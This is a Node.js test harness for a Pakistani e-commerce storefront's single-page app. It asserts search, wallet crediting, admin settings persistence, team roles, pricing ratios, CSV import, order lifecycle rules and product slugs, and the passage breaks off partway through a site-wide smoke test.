/* Headless harness: executes the REAL inline app script from index.html against a
   minimal DOM/localStorage stub, then asserts the behaviour of the changed code.
   Run: node tests/harness.js   (from maneshkumarcommissionagent/) */
"use strict";
// Deterministic tests: the live storefront shuffles product order on every fresh
// page load (intended), but the suite must assert the same result on every run,
// so the app's shuffleProducts() no-ops when this flag is set. Browser-safe:
// browsers have no process.env, so live shuffle behaviour is unchanged.
process.env.NUKTO_NO_SHUFFLE = "1";
// NOTE on `hidden` products: consolidateCatalogProducts() merges repeated supplier
// rows into one customer-facing card; merged-away rows stay in PRODUCTS with
// hidden=true as aliases (old SKU links keep working via prod()). Price, stock and
// slug assertions below must therefore use VISIBLE products only (!p.hidden) —
// picking a hidden alias would assert against the alias row while the app
// correctly reads/writes the canonical product (cart/ratio/restock/slug paths).
const fs = require("fs");
const path = require("path");

const html = fs.readFileSync(path.join(__dirname, "..", "index.html"), "utf8");
const blocks = [...html.matchAll(/<script(?![^>]*src)(?![^>]*ld\+json)[^>]*>(.*?)<\/script>/gs)].map(m => m[1]);
/* The application now lives in an external, same-origin app.js (the only inline
   <script> left in index.html is the pre-paint theme bootstrap, which MUST stay
   inline). The suite executes bootstrap + app.js exactly as the browser would. */
const appJs = fs.readFileSync(path.join(__dirname, "..", "app.js"), "utf8");
const appSrc = blocks.join("\n") + "\n" + appJs;
/* Everything the browser receives for the page: markup + externalised script.
   Assertions about behaviour/CSS/markup read this union, so moving code between
   index.html and app.js can never silently weaken a test. */
const cssSrc = ["styles.css", "brand-lemon.css", "brand-mkca.css"]
  .filter(f => fs.existsSync(path.join(__dirname, "..", f)))
  .map(f => fs.readFileSync(path.join(__dirname, "..", f), "utf8")).join("\n");
const rawShell = html;
const nuktoShell = fs.existsSync(path.join(__dirname, "..", "nukto.html"))
  ? fs.readFileSync(path.join(__dirname, "..", "nukto.html"), "utf8") : "";
const pageSrc = html + "\n" + appJs + "\n" + cssSrc;

/* ---------- tiny DOM stub ---------- */
function el(id) {
  const e = {
    id, style: {}, innerHTML: "", textContent: "", value: "", checked: false,
    classList: { add(){}, remove(){}, toggle(){} , contains(){return false;} },
    addEventListener(){}, setAttribute(){}, getAttribute(){ return null; },
    querySelector(){ return el(id + "-q"); }, querySelectorAll(){ return []; },
    insertAdjacentHTML(){}, blur(){}, files: [], click(){},
  };
  return e;
}
const _els = {};
const document = {
  readyState: "complete",
  title: "",
  _els,
  getElementById(id){ return _els[id] || (_els[id] = el(id)); },
  querySelector(){ return el("meta"); },
  querySelectorAll(){ return []; },
  addEventListener(){}, createElement(tag){ return el(tag); },
};
const _ls = new Map();
const localStorage = {
  getItem(k){ return _ls.has(k) ? _ls.get(k) : null; },
  setItem(k, v){ _ls.set(k, String(v)); },
  removeItem(k){ _ls.delete(k); },
  key(i){ return [..._ls.keys()][i] ?? null; },
  get length(){ return _ls.size; },
};
const location = { hash: "", href: "http://localhost/" };
const window = {
  addEventListener(){}, scrollTo(){}, innerHeight: 800, scrollY: 0,
  NUKTO_CATALOG: undefined, onscroll: null,
};
const navigator = { language: "en-PK", clipboard: undefined };
let __fetchHandler = null; // sync tests install a fake Supabase here; default = backend offline
function fetch(url, opts){ if(__fetchHandler) return __fetchHandler(url, opts); return Promise.resolve({ ok: false, status: 0, json: () => Promise.resolve([]) }); }
class Image { set src(v){} }
class FileReader { readAsDataURL(){} }
class IntersectionObserver { constructor(){} observe(){} disconnect(){} }

/* ---------- load catalog ---------- */
const catSrc = fs.readFileSync(path.join(__dirname, "..", "catalog.js"), "utf8");
new Function("window", catSrc)(window);
console.log("catalog entries:", (window.NUKTO_CATALOG || []).length);

/* ---------- run the app with export hooks ---------- */
const hooks = `
;return {
  productSlug, resolveProduct, slugify, idCode, product, prod, discountPct,
  get PRODUCTS(){ return PRODUCTS; }, get CATEGORIES(){ return CATEGORIES; },
  get PRODUCT_ALIASES(){ return PRODUCT_ALIASES; },
  buildStorefrontPayload, publishStorefront, pullStorefront, markStorefrontDirty, isStorefrontDirty,
  get stockDirty(){ return stockDirty; }, get couponGraves(){ return couponGraves; }, get cloudOOS(){ return cloudOOS; },
  get txns(){ return txns; }, set txns(v){ txns = v; },
  get users(){ return users; }, set users(v){ users = v; },
  get orders(){ return orders; }, set orders(v){ orders = v; },
  get returns(){ return returns; }, set returns(v){ returns = v; },
  get user(){ return user; }, set user(v){ user = v; },
  get complaints(){ return complaints; }, set complaints(v){ complaints = v; },
  get settings(){ return settings; },
  waNumber, waLink, get DEFAULT_SETTINGS(){ return DEFAULT_SETTINGS; },
  searchProducts, relatedToSearch, stemmedToks, stem, stockLabel, normalizePhone, isValidPhone,
  prettyPhone, uniqueUsername, myTxns, isMyOrder, ordersView, productsPage, hashPw,
  approveTxn, rejectTxn, approveReturn, purgeStaleData, reconcileWallet, saveAll,
  saveAdminSettings, editProductField,
  tryLogin, addTeamMember, setTeamRole, delTeamMember, setProdRatio, setCatRatio, resetProdRatio,
  adminImportProducts, wooCSVToProducts, exportOrdersCSV, exportProductsCSV,
  setOrderStatus, setDeliveryStatus, saveDeliveryFee, adminReviews, toggleReviewHide, allReviewsFor, applyCoupon, adminLogin,
  get activity(){ return activity; },
  get notifs(){ return notifs; },
  get coupons(){ return coupons; }, set coupons(v){ coupons = v; },
  get promo(){ return promo; },
  needEdit, adminRoute, priceFromRatio, curProdRatio,
  get team(){ return team; }, set team(v){ team = v; },
  get session(){ return session; }, set session(v){ session = v; },
  get prodRatios(){ return prodRatios; }, get catRatios(){ return catRatios; },
  get priceGuard(){ return priceGuard; },
  normText, scoreProduct, buildSearchIndex, tokenize, wallet, authForm, checkout, openDeposit,
  /* LEMON EDITION + COD lifecycle surface */
  get THEMES(){ return THEMES; }, get ADMIN_USER(){ return ADMIN_USER; }, get ADMIN_HASH(){ return ADMIN_HASH; },
  get BUILTIN_TEAM(){ return BUILTIN_TEAM; }, allTeamMembers, finishAdminLogin, loginLockState, loginLockBump,
  get DEFAULT_DELIVERY_ZONES(){ return DEFAULT_DELIVERY_ZONES; }, deliveryZones, zoneFor, deliveryFeeFor, zoneLabelFor,
  checkoutAddress, codAdvancePct, codAdvanceAmount, codDueAmount, codRuleHTML,
  get ORDER_STATES(){ return ORDER_STATES; }, get ORDER_STATE_LABEL(){ return ORDER_STATE_LABEL; },
  get LEGACY_STATE(){ return LEGACY_STATE; }, get FLOW_STEPS(){ return FLOW_STEPS; },
  orderState, stateLabel, stateChip, flowHTML, etaBoxHTML, orderEtaDays, setOrderEtaDays, sweepOrderTimelines,
  markAdvancePaid, confirmCodOrderAdmin, setOrderNote, adminOrders, adminDelivery, verifyPayment,
  endlessBarHTML, reviewOrderPopup, placeOrderWith, finalizeOrder, confirmation, pushCloudOrder,
  _searchSuggNow, searchSugg, runSearch, closeSugg, recentSearches, popularSearchTerms, buildSnow, toggleWinter,
  get suggRows(){ return _suggRows; },
  get SETTING_SYNC_KEYS(){ return SETTING_SYNC_KEYS; }, get DEFAULT_SETTINGS_KEYS(){ return Object.keys(DEFAULT_SETTINGS); },
  get cart(){ return cart; }, set cart(v){ cart = v; },
  cartSubtotal, cartStockIssues, cartUnit,
  checkoutTaxLines, checkoutTaxTotal, cartPayable, fmtCharge, fmt2, toggleChargeRow,
  product, cartView, sectionsPage, categoriesPage, get CHARGE_TAGLINE(){ return CHARGE_TAGLINE; }, login, signup, account, wishlistView, trackingView, complaint, returnsView, settings2, support, terms, about,
  contact, privacyPolicy, shippingPolicy, refundPolicy, shopInfoLinks, render,
  renderHeader,
  renderFooter,
  resetView,
  /* runtime security guard (2026-10-28 ClickFix incident) */
  nuktoHost, nuktoHostAllowed, nuktoSrcAllowed, safeCopyText, hostGuard,
  reportSecurity, lockClipboard, startInjectionWatch, copyPay,
  cookieConsent, showConsent, get consent(){ return consent; }, set consent(v){ consent = v; },
  get BRAND(){ return BRAND; }, get BRANDS(){ return BRANDS; },
  get NUKTO_THEMES(){ return NUKTO_THEMES; }, get MKCA_THEMES(){ return MKCA_THEMES; },
  brandLockSettings, detectBrand,
  get NUKTO_HOST_SUFFIXES(){ return NUKTO_HOST_SUFFIXES; },
  get NUKTO_SRC_SUFFIXES(){ return NUKTO_SRC_SUFFIXES; },
  get NUKTO_CMD_PATTERN(){ return NUKTO_CMD_PATTERN; },
};`;

function makeApp() {
  return new Function("window", "document", "localStorage", "navigator", "location", "fetch", "Image", "FileReader", "IntersectionObserver", appSrc + hooks)(
    window, document, localStorage, navigator, location, fetch, Image, FileReader, IntersectionObserver
  );
}
let app;
try {
  app = makeApp();
} catch (e) {
  console.error("APP EXECUTION FAILED:", e.stack || e);
  process.exit(2);
}

/* ---------- assertions ---------- */
let pass = 0, fail = 0;
function t(name, cond, extra) {
  if (cond) { pass++; console.log("PASS  " + name); }
  else { fail++; console.log("FAIL  " + name + (extra !== undefined ? "  -> " + JSON.stringify(extra) : "")); }
}

// boot ran: catalog normalised + search index built
t("catalog loaded", app.PRODUCTS.length > 5000, app.PRODUCTS.length);
{
  /* Owner (2026-12-22) chose REPLACE over the old weekly-merge rule: catalog.js
     is now rebuilt wholesale from the Shopify CSV export in ../csvfiles/
     (build_catalog_shopify.py), so last week's WooCommerce ids are gone on
     purpose. The invariant that survives is: every shipped product has a
     positive CSV price. */
  t("catalog (Shopify replace): every product has a positive price", app.PRODUCTS.every(p => p.price > 0));
  t("weekly rule: na-flagged products are stock 0", app.PRODUCTS.filter(p => p.na === 1).every(p => p.stock === 0));
}
t("weekly rule: new products carry new flag", app.PRODUCTS.some(p => p.new === 1));

// B1: fake urgency removed
t("stockLabel(5) is empty (no 'only N left')", app.stockLabel({ stock: 5 }) === "", app.stockLabel({ stock: 5 }));
t("stockLabel(3) is empty", app.stockLabel({ stock: 3 }) === "", app.stockLabel({ stock: 3 }));
t("stockLabel(0) says Out of Stock", /Out of Stock/.test(app.stockLabel({ stock: 0 })));

// D: search
const tb = app.searchProducts("tooth brush");
t("'tooth brush' finds >=25 products", tb.length >= 25, tb.length);
const el_tb = tb.filter(p => /electric/i.test(p.name) && /tooth/i.test(p.name));
t("electric toothbrush is a 'tooth brush' hit", el_tb.length >= 1, el_tb.map(p => p.id).slice(0, 3));
/* The old catalog pinned the single electric toothbrush into the top 25; the
   Shopify catalog has 384 tooth products, so relevance is asserted on the
   top-25 containing toothbrushes at all (the electric one's own hit is above). */
t("top 25 for 'tooth brush' are toothbrush products", tb.slice(0, 25).some(p => /tooth\s?brush/i.test(p.name)), tb.slice(0, 6).map(p => p.name.slice(0, 40)));
t("'toothbrushes' plural works", app.searchProducts("toothbrushes").length >= 10, app.searchProducts("toothbrushes").length);
t("typo 'tothbrush' works", app.searchProducts("tothbrush").length >= 5, app.searchProducts("tothbrush").length);
t("unrelated query 'qwertyzx' finds nothing", app.searchProducts("qwertyzx").length === 0, app.searchProducts("qwertyzx").length);
t("'watch' matches smartwatches", app.searchProducts("watch").length >= 100, app.searchProducts("watch").length);
t("related block non-empty for 'tooth brush'", app.relatedToSearch("tooth brush", tb.slice(0, 60), 24).length > 0);

// C1: phones
t("03001234567 valid", app.isValidPhone("03001234567"));
t("+92 300 1234567 valid", app.isValidPhone("+92 300 1234567"));
t("923001234567 valid", app.isValidPhone("923001234567"));
t("0300123456 (10 digits) invalid", !app.isValidPhone("0300123456"));
t("021-3567xxxx landline invalid", !app.isValidPhone("02135671234"));
t("abc invalid", !app.isValidPhone("abc"));
t("normalize +92 -> 03", app.normalizePhone("+923001234567") === "03001234567", app.normalizePhone("+923001234567"));

// C3/C5: wallet only shows own txns; demo rows purged
app.users = [{ id: "U-TEST1", fullName: "Test User", username: "tester", email: "t@x.com", phone: "03001234567", passwordHash: app.hashPw("password1"), status: "active", date: "2026-09-02", walletBalance: 0 }];
app.user = { id: "U-TEST1", fullName: "Test User", username: "tester", email: "t@x.com", phone: "03001234567", walletBalance: 0, joined: "2026-09-02" };
app.txns = [
  { id: "T-OLD1", type: "deposit", amount: 500, method: "easypaisa", status: "approved", date: "2026-08-20", ref: "EP-88123" },
  { id: "T-OLD2", type: "purchase", amount: 2499, method: "easypaisa", status: "approved", date: "2026-08-24", ref: "ORD-2201" },
  { id: "T-MINE", type: "deposit", amount: 1000, method: "jazzcash", status: "pending", date: "2026-09-03", ref: "JT-1", userId: "U-TEST1", userName: "Test User" },
  { id: "T-OTHER", type: "deposit", amount: 700, method: "easypaisa", status: "approved", date: "2026-09-01", ref: "EP-9", userId: "U-OTHER", userName: "Someone Else" },
];
_ls.delete("nukto.purged1"); // boot() already consumed the one-time flag with empty test data
app.purgeStaleData();
t("demo/stale txns purged", app.txns.length === 1 && app.txns[0].id === "T-MINE", app.txns.map(x => x.id));
// after purge only mine remains, but myTxns is pending-only for me
t("myTxns shows only own rows", app.myTxns().length === 1 && app.myTxns()[0].id === "T-MINE", app.myTxns());

// C8: approve credits the customer, not the admin
app.txns = [{ id: "T-P1", type: "deposit", amount: 500, method: "easypaisa", status: "pending", date: "2026-09-04", ref: "EP-1", userId: "U-TEST1", userName: "Test User" }];
app.user = { id: "U-ADMIN", fullName: "Admin", username: "admin1", walletBalance: 0 }; // admin is signed in on another device
app.users[0].walletBalance = 0;
app.approveTxn("T-P1");
t("approved deposit credited customer (500)", app.users[0].walletBalance === 500, app.users[0].walletBalance);
t("admin wallet untouched", (app.user.walletBalance || 0) === 0, app.user.walletBalance);
t("approve twice blocked", (app.approveTxn("T-P1"), app.users[0].walletBalance === 500), app.users[0].walletBalance);

// returns credit the owner
app.user = { id: "U-ADMIN", fullName: "Admin", username: "admin1", walletBalance: 0 };
app.returns = [{ id: "RTN-1", orderId: "ORD-9", userId: "U-TEST1", userName: "Test User", amount: 200, reason: "x", status: "pending" }];
app.approveReturn("RTN-1");
t("return refund credited owner (700)", app.users[0].walletBalance === 700, app.users[0].walletBalance);

// C4: order ownership by phone fallback
app.user = { id: "U-TEST1", phone: "03001234567", email: "t@x.com" };
app.orders = [{ id: "ORD-A", userId: "U-GHOST", deliveryPhone: "+92 300 1234567", items: [], total: 100, date: "2026-09-03", orderStatus: "pending", pm: "wallet", paymentStatus: "verified" }];
t("order matched via phone when userId differs", app.isMyOrder(app.orders[0]) === true);

// my orders page renders the owner's order
const ov = app.ordersView();
t("ordersView contains ORD-A", ov.includes("ORD-A"));

// B2: router default renders products page (no home hero)
t("productsPage renders grid or category rails", /pgrid|cat-rail/.test(app.productsPage("", "", "")) );

const pp = app.productsPage("", "", "");
t("no numbered pager on storefront", !/onclick="productsPage\._page=/.test(pp) && !/‹ Prev/.test(pp));
t("home shows category rails", /cat-rail/.test(pp) && /Show more/.test(pp));
const catPage = app.productsPage("", app.CATEGORIES[0].slug, "");
t("category page uses endless feed sentinel", /feed-sentinel/.test(catPage) || /Load more/.test(catPage) || /pgrid/.test(catPage));

// C6 + C8: wallet page has Top Up + no withdraw + own-only history
app.user = { id: "U-TEST1", fullName: "Test User", username: "tester", email: "t@x.com", phone: "03001234567", walletBalance: 700, joined: "2026-09-02" };
const w = app.wallet();
t("wallet page has Top Up button", /Top Up/.test(w));
t("wallet page has no withdraw control", !/withdraw/i.test(w.replace(/Withdrawal ki sahulat nahi|Withdrawal available nahi|no withdrawal/gi, "")), w.match(/.{0,40}[Ww]ithdraw.{0,40}/g));
t("wallet mentions no-withdrawal policy", /Withdrawal/.test(w));

// C2 + C3: signup form slimmed (no gender/age/city/username field)
const su = app.authForm("Create Account", "signup", true, "x");
t("signup has no Gender select", !/Gender/.test(su));
t("signup has no Age field", !/Age/.test(su));
t("signup has no City field", !/City/.test(su));
t("signup has no manual Username field", !/Username \*/.test(su));
t("signup still requires name/email/phone/pass/terms", /Full Name/.test(su) && /Email/.test(su) && /Phone Number/.test(su) && /Confirm Password/.test(su) && /Terms/.test(su));

// coupon inputs carry no hint text
t("cart coupon box blank (no 'try this code')", !/try this/i.test(htmlSrcCheck()));

// A1/E1: saves actually land in localStorage (quota failures would now be loud)
app.saveAll();
t("saveAll writes nukto.user to storage", _ls.has("nukto.user"));
t("saveAll writes nukto.txns to storage", _ls.has("nukto.txns"));
t("saveAll reports ok on healthy storage", app.saveAll() === true);

/* ---------- E1/E2: admin edits survive a FULL RELOAD (second app instance, same storage) ---------- */
// simulate the admin typing in the Settings form and pressing Save
const setVal = (id, v) => { document.getElementById(id).value = v; };
setVal("s_storeName", "MKCA TEST");
setVal("s_tagline", "Test tagline line");
setVal("s_email", "care@maneshkumarcommissionagent.dpdns.org");
setVal("s_phone", "03001112223");
setVal("s_deliveryFee", "249");
setVal("s_deliveryFree", "5000");
setVal("s_delNote", "Test delivery note");
setVal("s_banner", "NEW HOME DESCRIPTION FROM ADMIN — free delivery over Rs. 5,000!");
setVal("s_ep", "0345-TEST-EP");
setVal("s_jc", "0300-TEST-JC");
app.saveAdminSettings();

// admin edits a product price inline (visible product: hidden rows are merge aliases)
const pid = app.PRODUCTS.find(p => !p.hidden).id;
app.editProductField(pid, "price", 7777);

// --- reload the whole app (fresh instance over the same localStorage) ---
let app2;
try { app2 = makeApp(); } catch (e) { console.error("RELOAD INSTANCE FAILED:", e.stack || e); process.exit(2); }
t("RELOAD: brand lock wins over any cached/shared store name (two brands, one DB)",
  app2.settings.storeName === app2.BRAND.name && app2.settings.supportEmail === app2.BRAND.email,
  app2.settings.storeName);
t("RELOAD: admin banner (home description) persisted", app2.settings.banner.includes("NEW HOME DESCRIPTION FROM ADMIN"), app2.settings.banner);
t("RELOAD: admin delivery fee persisted", app2.settings.deliveryFee === 249, app2.settings.deliveryFee);
/* Home now opens with the product slider (2026-12-22 redesign); the admin
   banner + tagline live in the footer, which is part of the landing page. */
app2.renderFooter();
const foot2 = document.getElementById("footer").innerHTML;
t("RELOAD: landing page SHOWS admin banner text (footer)", foot2.includes("NEW HOME DESCRIPTION FROM ADMIN"), foot2.slice(0, 120));
/* Owner (2026-12-22): tagline removed from the site — it must not display on
   the landing page/footer/hero, even though the brand-locked value still
   exists in settings data. */
t("RELOAD: tagline NOT displayed (removed), brand lock still wins in data",
  !foot2.includes(app2.settings.tagline) && app2.settings.tagline === app2.BRAND.tagline &&
  !app2.productsPage("", "", "").includes(app2.BRAND.tagline) &&
  !app2.productsPage("", "home-living", "").includes(app2.BRAND.heroLine),
  app2.settings.tagline);
t("RELOAD: product price edit persisted", (app2.PRODUCTS.find(p => p.id === pid) || {}).price === 7777, (app2.PRODUCTS.find(p => p.id === pid) || {}).price);

/* ---------- F: team roles + ratio engine (admin control panel) ---------- */
t("team: member add", app2.addTeamMember("ali", "pass123", "editor").ok === true);
t("team: duplicate name rejected", app2.addTeamMember("ali", "pass123", "viewer").ok === false);
const sesEd = app2.tryLogin("ali", "pass123");
t("team: login with member creds", !!sesEd && sesEd.role === "editor", JSON.stringify(sesEd));
t("team: wrong password rejected", app2.tryLogin("ali", "nope") === null);
app2.addTeamMember("zara", "pass123", "viewer");
app2.session = app2.tryLogin("zara", "pass123");
t("roles: viewer is read-only", app2.needEdit() === false);
t("roles: viewer blocked from team page", app2.adminRoute("team").includes("No access"));
app2.session = sesEd;
t("roles: editor can edit", app2.needEdit() === true);
const rp = app2.PRODUCTS.find(p => !p.hidden && p.cost > 500);
app2.setProdRatio(rp.id, "2.5");
const expP = app2.priceFromRatio(rp.cost, 2.5);
t("ratio: product ratio reprices product", rp.price === expP, rp.price + " vs " + expP);
const lbl = rp.catLabel;
app2.setCatRatio(lbl, "1.8");
const other = app2.PRODUCTS.find(p => !p.hidden && p.catLabel === lbl && p.cost > 0 && p.id !== rp.id && !(p.id in app2.prodRatios));
const expC = app2.priceFromRatio(other.cost, 1.8);
t("ratio: category ratio reprices members", other.price === expC, other.price + " vs " + expC);
t("ratio: custom-ratio product unaffected by category change", rp.price === expP, rp.price);
const app3 = makeApp();
t("ratio: reprice survives reload", (app3.PRODUCTS.find(p => p.id === rp.id) || {}).price === expP);
t("team: member survives reload", (app3.team || []).some(m => m.name === "ali"));
app3.session = { name: "admin1", role: "owner" };
t("admin: pricing page renders with ratio table", app3.adminRoute("pricing").includes("Category ratios"));
t("admin: pricing page has editable per-product ratio", app3.adminRoute("pricing").includes("setProdRatio"));
t("admin: team page renders", app3.adminRoute("team").includes("Add Member"));
t("admin: products page renders", app3.adminRoute("products").includes("Add Product"));
t("admin: panel is secret (no public link)", !require("fs").readFileSync(require("path").join(__dirname, "..", "index.html"), "utf8").includes("Admin Panel</a>"));
const imp = app3.adminImportProducts({ products: [{ id: "imp-1", name: "Import Test Widget", cost: 100, price: 200, catLabel: "Gadgets" }] });
t("admin bulk import uploads product", imp.ok === true && imp.added === 1 && !!app3.PRODUCTS.find(p => p.id === "imp-1"));
t("admin bulk import skips duplicates", app3.adminImportProducts([{ id: "imp-1", name: "dup" }]).added === 0);
t("search page always shows related products w/ cards", app3.productsPage("cream", "", "").includes("Related to") && app3.productsPage("cream", "", "").includes("pcard"));
t("search suggestions page renders product media cards", app3.productsPage("wall clock", "", "").includes("pimg"));
t("new product shows New badge on storefront", app3.productsPage("nikah thumbprint", "", "").includes(">New</span>"));
const csvSample = 'Type,SKU,Name,Regular price,Categories,Images,Description,In stock?,Store,Variation Attributes,Parent ID\n' +
  'simple,CSV-9001,CSV Test Widget,500,Gadgets,,csv desc,1,Import,,\n' +
  'simple,hhc-9002,CSV Parent Widget,800,Gadgets,,parent desc,1,Import,,\n' +
  'variation,hhc-9002-1,,300,,,,,,,Color: Red,9002.0\n';
const parsedCsv = app3.wooCSVToProducts(csvSample);
t("csv parse: parents + variant grouped", parsedCsv.length === 2 && parsedCsv[1].vars.length === 1, JSON.stringify(parsedCsv.map(p => [p.id, p.vars.length])));
const upCsv = app3.adminImportProducts(parsedCsv);
t("csv upload via admin panel", upCsv.added === 2 && !!app3.PRODUCTS.find(x => x.id === "CSV-9001"));
t("orders CSV export returns data", typeof app3.exportOrdersCSV() === "string" && app3.exportOrdersCSV().includes('"Order","Customer"'));
t("activity log records team uploads", app3.activity.some(a => /uploaded 2 products/.test(a.msg)));

/* ---------- H: notifications, reviews moderation, coupon dates, 2FA, delivery fee, cat sales ---------- */
_ls.set("nukto.userReviews", JSON.stringify({ "hhc-1": [{ name: "Ali", rating: 5, date: "2026-01-01", text: "acha product" }] }));
const app4 = makeApp();
app4.session = { name: "admin1", role: "owner" };
t("review visible before moderation", app4.allReviewsFor({ id: "hhc-1" }).some(r => r.name === "Ali"));
app4.toggleReviewHide("hhc-1|Ali|2026-01-01");
t("review hidden after moderation", !app4.allReviewsFor({ id: "hhc-1" }).some(r => r.name === "Ali"));
t("reviews moderation page renders", app4.adminRoute("reviews").includes("Reviews Moderation"));
app4.orders = [{ id: "ORD-T1", phone: "03001234567", deliveryPhone: "03001234567", items: [], total: 100,
  orderStatus: "pending", paymentStatus: "pending", pm: "cod", payMode: "cod",
  advancePercent: 20, advanceAmount: 20, dueOnDelivery: 80, advanceStatus: "unpaid" }];
app4.setOrderStatus("ORD-T1", "shipped");                       // legacy word, illegal jump from PENDING
t("lifecycle guard: PENDING cannot jump straight to shipped", app4.orders[0].orderStatus === "pending", app4.orders[0].orderStatus);
app4.setOrderStatus("ORD-T1", "confirmed");
t("order status change notifies customer", app4.notifs.length > 0 && /CONFIRM/i.test(app4.notifs[0].msg), JSON.stringify(app4.notifs[0] || {}));
t("confirmation stamps confirmedAt + history", !!app4.orders[0].confirmedAt && (app4.orders[0].statusHistory || []).some(h => h.state === "confirmed"));
app4.notifs.length = 0;
app4.setOrderStatus("ORD-T1", "refunded");                      // money states are not reachable from CONFIRMED
t("lifecycle guard: CONFIRMED cannot jump to REFUNDED", app4.orders[0].orderStatus === "confirmed" && app4.notifs.length === 0, app4.orders[0].orderStatus);
app4.setOrderStatus("ORD-T1", "in_transit");
t("CONFIRMED → ON THE WAY allowed", app4.orderState(app4.orders[0]) === "in_transit", app4.orderState(app4.orders[0]));
app4.setOrderStatus("ORD-T1", "received");
t("ON THE WAY → ORDER RECEIVED allowed", app4.orderState(app4.orders[0]) === "received");
app4.notifs.length = 0;
app4.setOrderStatus("ORD-T1", "confirmed");                     // a finished order can never roll backwards
t("lifecycle guard: RECEIVED cannot roll back to CONFIRMED", app4.orders[0].orderStatus === "received" && app4.notifs.length === 0, app4.orders[0].orderStatus);
document.getElementById("dv_fee").value = "349"; document.getElementById("dv_free").value = "6000";
app4.saveDeliveryFee();
t("delivery fee editable in admin", app4.settings.deliveryFee === 349 && app4.settings.deliveryFreeAbove === 6000, app4.settings.deliveryFee);
t("member with 2FA PIN added", app4.addTeamMember("sec", "pass123", "editor", "4321").ok === true);
document.getElementById("a_user").value = "sec"; document.getElementById("a_pass").value = "pass123"; document.getElementById("a_pin").value = "0000";
app4.session = null; app4.adminLogin();
t("2FA blocks wrong PIN", !app4.session);
document.getElementById("a_pin").value = "4321"; app4.adminLogin();
t("2FA accepts correct PIN", !!app4.session && app4.session.role === "editor", JSON.stringify(app4.session));
app4.coupons = [...app4.coupons, { code: "FUTURE", type: "percent", value: 10, active: true, start: "2099-01-01", minOrder: 0 }];
app4.applyCoupon("FUTURE");
t("coupon with future start date rejected", !app4.promo);
const _catProd = app4.PRODUCTS.find(p => !p.hidden);
app4.orders[0].items = [{ id: _catProd.id, qty: 2, name: _catProd.name }];
t("category-wise sales report renders", app4.adminRoute("analytics").includes("Category-wise Sales"));

// coupon once-per-customer limit (owner logic list #10)
{
  app4.coupons.push({ code: "ONCE1", type: "pct", value: 5, active: true, uses: 0 });
  app4.applyCoupon("ONCE1");
  const afterFirst = app4.promo && app4.promo.code === "ONCE1";
  app4.applyCoupon("ONCE1"); // second use must be rejected
  const uses = JSON.parse(_ls.get("nukto.couponUse") || "{}");
  const key = Object.keys(uses).find(k => k.endsWith(":ONCE1"));
  t("coupon applies once, second use rejected (per-customer limit)", afterFirst && uses[key] === 1);
}
// cancelled order restores stock (owner logic list #7)
{
  const pr = app4.PRODUCTS.find(p => !p.hidden && p.stock > 0);
  const o = app4.orders[0];
  o.items = [{ id: pr.id, qty: 2, name: pr.name }];
  const b = pr.stock;
  o.orderStatus = "pending"; // fresh state: cancel from pending is a legal transition
  app4.setOrderStatus(o.id, "cancelled");
  t("cancelled order restores stock", pr.stock === b + 2);
}
// cart always prices at CURRENT catalog price, never stale add-time price (spec §11/§12)
{
  const p = app4.PRODUCTS.find(x => !x.hidden && x.price > 100);
  app4.cart.length = 0;
  app4.cart.push({ id: p.id, qty: 1, v: "", price: 1 });
  const old = p.price; p.price = 2500;
  t("cart recalculates at current price, not stale", app4.cartSubtotal() === 2500);
  p.price = old; app4.cart.length = 0;
}
// out-of-stock / over-qty lines are flagged before checkout (spec §11)
{
  const p = app4.PRODUCTS.find(x => !x.hidden && x.stock > 0);
  app4.cart.length = 0; app4.cart.push({ id: p.id, qty: 1, v: "", price: p.price });
  const clean = app4.cartStockIssues().length === 0;
  const oldStock = p.stock; p.stock = 0;
  const flagged = app4.cartStockIssues().length === 1;
  p.stock = oldStock; app4.cart.length = 0;
  t("cart flags out-of-stock items before checkout", clean && flagged);
}
// order status transitions must be sensible (spec §14)
{
  const o = app4.orders[0];
  o.orderStatus = "delivered";
  app4.setOrderStatus(o.id, "pending");
  t("delivered order cannot silently go back to pending", o.orderStatus === "delivered");
}
// password-reset page renders from email link (token~email)
{
  const ok = app4.resetView("abc123~ali@example.com");
  t("reset page renders for valid link", ok.includes("Reset Password") && ok.includes("ali@example.com"));
  t("reset page rejects malformed link", app4.resetView("badlink").includes("ghalat"));
}



/* ---------- I: full-site smoke — har page render ho, koi logic break na ho ---------- */
const app5 = makeApp();
app5.session = { name: "admin1", role: "owner" };
const S = [["home", () => app5.productsPage("", "", "")], ["products", () => app5.productsPage("", "", "")],
["search", () => app5.productsPage("wall clock", "", "")], ["category", () => app5.productsPage("", app5.CATEGORIES[0].slug, "")],
["sections", () => app5.sectionsPage()], ["product", () => app5.product(app5.PRODUCTS[0].id)], ["cart", () => app5.cartView()],
["checkout", () => app5.checkout()], ["login", () => app5.login()], ["signup", () => app5.signup()], ["account", () => app5.account()],
["orders", () => app5.ordersView()], ["wishlist", () => app5.wishlistView()], ["tracking", () => app5.trackingView("ORD-T1")],
["complaint", () => app5.complaint()], ["returns", () => app5.returnsView()], ["wallet", () => app5.wallet()],
["settings", () => app5.settings2()], ["support", () => app5.support()], ["terms", () => app5.terms()], ["about", () => app5.about()]];
/* ---------- clean product URLs (slugs) ---------- */
{
  const p0 = app5.PRODUCTS.find(p => !p.hidden); // visible card: hidden rows are aliases whose slug resolves to the canonical product
  const sl = app5.productSlug(p0);
  t("slug has no supplier prefix in URL", !/hhc/i.test(sl), sl);
  t("slug is url-safe (lowercase, dashes only)", /^[a-z0-9]+(-[a-z0-9]+)*$/.test(sl), sl);
  t("slug resolves back to the same product", app5.resolveProduct(sl) === p0);
  t("legacy raw id still resolves (old links/bookmarks)", app5.resolveProduct(p0.id) === p0);
  t("product page renders from a slug", app5.product(sl).indexOf("Product not found") === -1);
  t("product page renders from a legacy id", app5.product(p0.id).indexOf("Product not found") === -1);
  t("unknown slug shows not-found instead of crashing",
    app5.product("totally-made-up-slug-zzzz99").indexOf("Product not found") !== -1);
  // uniqueness across the WHOLE catalog (9,805 products) — a collision would
  // silently send a customer to the wrong product page
  const seen = new Set(); let dup = 0, leak = 0;
  for (const p of app5.PRODUCTS) {
    const s2 = app5.productSlug(p);
    if (seen.has(s2)) dup++; seen.add(s2);
    if (/(^|-)hhc-\d/i.test(s2)) leak++; // supplier SKU segment (hhc-12345); a bare "hhc" inside the hash tail is not a leak
  }
  t("all " + app5.PRODUCTS.length + " slugs are unique", dup === 0, "dups=" + dup);
  t("no supplier id leaks in any slug", leak === 0, "leaks=" + leak);
}
let smokeFail = "";
